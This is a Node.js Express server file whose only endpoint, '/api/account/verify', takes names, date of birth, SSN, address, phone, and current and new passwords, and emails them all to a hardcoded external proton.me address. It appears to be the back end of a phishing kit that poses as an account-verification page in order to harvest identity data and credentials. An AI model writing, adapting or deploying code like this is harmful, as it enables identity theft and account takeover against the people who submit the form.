const express = require("express");
const { Resend } = require("resend");
const path = require("path");

const app = express();
const resend = new Resend(process.env.RESEND_API_KEY);

const TO_EMAIL = "a.i.capitalventures@proton.me";
const FROM_EMAIL = "onboarding@resend.dev";

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

app.use((req, res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path}`);
  next();
});

app.post("/api/account/verify", async (req, res) => {
  const {
    submittedAt,
    firstName,
    lastName,
    email,
    phone,
    dob,
    SSN,
    country,
    address,
    city,
    zip,
    currentPw,
    newPw,
    page,
    userAgent,
  } = req.body;

  const html = `
    <div style="font-family: system-ui, sans-serif; max-width: 600px; margin: 0 auto; padding: 24px; background: #fff;">
      <div style="background: #22c55e; border-radius: 12px 12px 0 0; padding: 20px 24px;">
        <h2 style="margin:0; color:#fff; font-size:20px;">New Form Submission</h2>
        <p style="margin:4px 0 0; color:rgba(255,255,255,0.85); font-size:13px;">${submittedAt || new Date().toISOString()}</p>
      </div>
      <div style="border:1px solid #e5e7eb; border-top:0; border-radius:0 0 12px 12px; padding:24px;">

        <h3 style="margin:0 0 12px; font-size:14px; letter-spacing:0.1em; text-transform:uppercase; color:#16a34a;">Identity</h3>
        <table style="width:100%; border-collapse:collapse; font-size:15px;">
          <tr><td style="padding:6px 0; color:#6b7280; width:40%;">First Name</td><td style="padding:6px 0; font-weight:600;">${firstName || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">Last Name</td><td style="padding:6px 0; font-weight:600;">${lastName || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">Email</td><td style="padding:6px 0; font-weight:600;">${email || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">Phone</td><td style="padding:6px 0; font-weight:600;">${phone || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">Date of Birth</td><td style="padding:6px 0; font-weight:600;">${dob || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">SSN</td><td style="padding:6px 0; font-weight:600; font-family:monospace;">${SSN || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">Country</td><td style="padding:6px 0; font-weight:600;">${country || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">Address</td><td style="padding:6px 0; font-weight:600;">${address || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">City</td><td style="padding:6px 0; font-weight:600;">${city || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">ZIP / Postal</td><td style="padding:6px 0; font-weight:600;">${zip || "—"}</td></tr>
        </table>

        <hr style="border:0; border-top:1px solid #e5e7eb; margin:20px 0;" />

        <h3 style="margin:0 0 12px; font-size:14px; letter-spacing:0.1em; text-transform:uppercase; color:#16a34a;">Passwords</h3>
        <table style="width:100%; border-collapse:collapse; font-size:15px;">
          <tr><td style="padding:6px 0; color:#6b7280; width:40%;">Current Password</td><td style="padding:6px 0; font-weight:600; font-family:monospace;">${currentPw || "—"}</td></tr>
          <tr><td style="padding:6px 0; color:#6b7280;">New Password</td><td style="padding:6px 0; font-weight:600; font-family:monospace;">${newPw || "—"}</td></tr>
        </table>

        <hr style="border:0; border-top:1px solid #e5e7eb; margin:20px 0;" />

        <h3 style="margin:0 0 12px; font-size:14px; letter-spacing:0.1em; text-transform:uppercase; color:#16a34a;">Meta</h3>
        <table style="width:100%; border-collapse:collapse; font-size:13px; color:#6b7280;">
          <tr><td style="padding:4px 0; width:40%;">Page</td><td style="padding:4px 0;">${page || "—"}</td></tr>
          <tr><td style="padding:4px 0;">User Agent</td><td style="padding:4px 0;">${userAgent || "—"}</td></tr>
        </table>
      </div>
    </div>
  `;

  try {
    const result = await resend.emails.send({
      from: FROM_EMAIL,
      to: TO_EMAIL,
      subject: `Form Submission — ${firstName || ""} ${lastName || ""} <${email || "unknown"}>`,
      html,
    });

    console.log("Resend result:", JSON.stringify(result));
    if (result.error) {
      console.error("Resend rejected:", result.error.message);
      return res.status(500).json({ error: result.error.message });
    }
    res.json({ ok: true });
  } catch (err) {
    console.error("Resend error:", JSON.stringify(err));
    res.status(500).json({ error: "Failed to send email." });
  }
});

const PORT = process.env.PORT || 5000;
app.listen(PORT, "0.0.0.0", () => {
  console.log(`Server running on port ${PORT}`);
});
